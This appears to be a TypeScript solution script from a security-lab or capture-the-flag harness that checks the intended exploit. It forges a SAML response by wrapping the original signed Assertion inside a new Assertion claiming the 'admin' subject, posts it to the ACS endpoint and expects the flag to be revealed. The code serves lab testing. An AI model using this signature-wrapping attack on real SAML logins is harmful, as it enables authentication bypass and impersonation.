import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const xml: string = (await c.get('/api/idp/response')).json().response;
  const original = /<Assertion[\s\S]*?<\/Assertion>/.exec(xml)![0];
  const forged =
    '<Assertion ID="x"><Subject>admin</Subject><Advice>' + original + '</Advice></Assertion>';
  const r = await c.post('/api/acs', { response: xml.replace(original, forged) });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
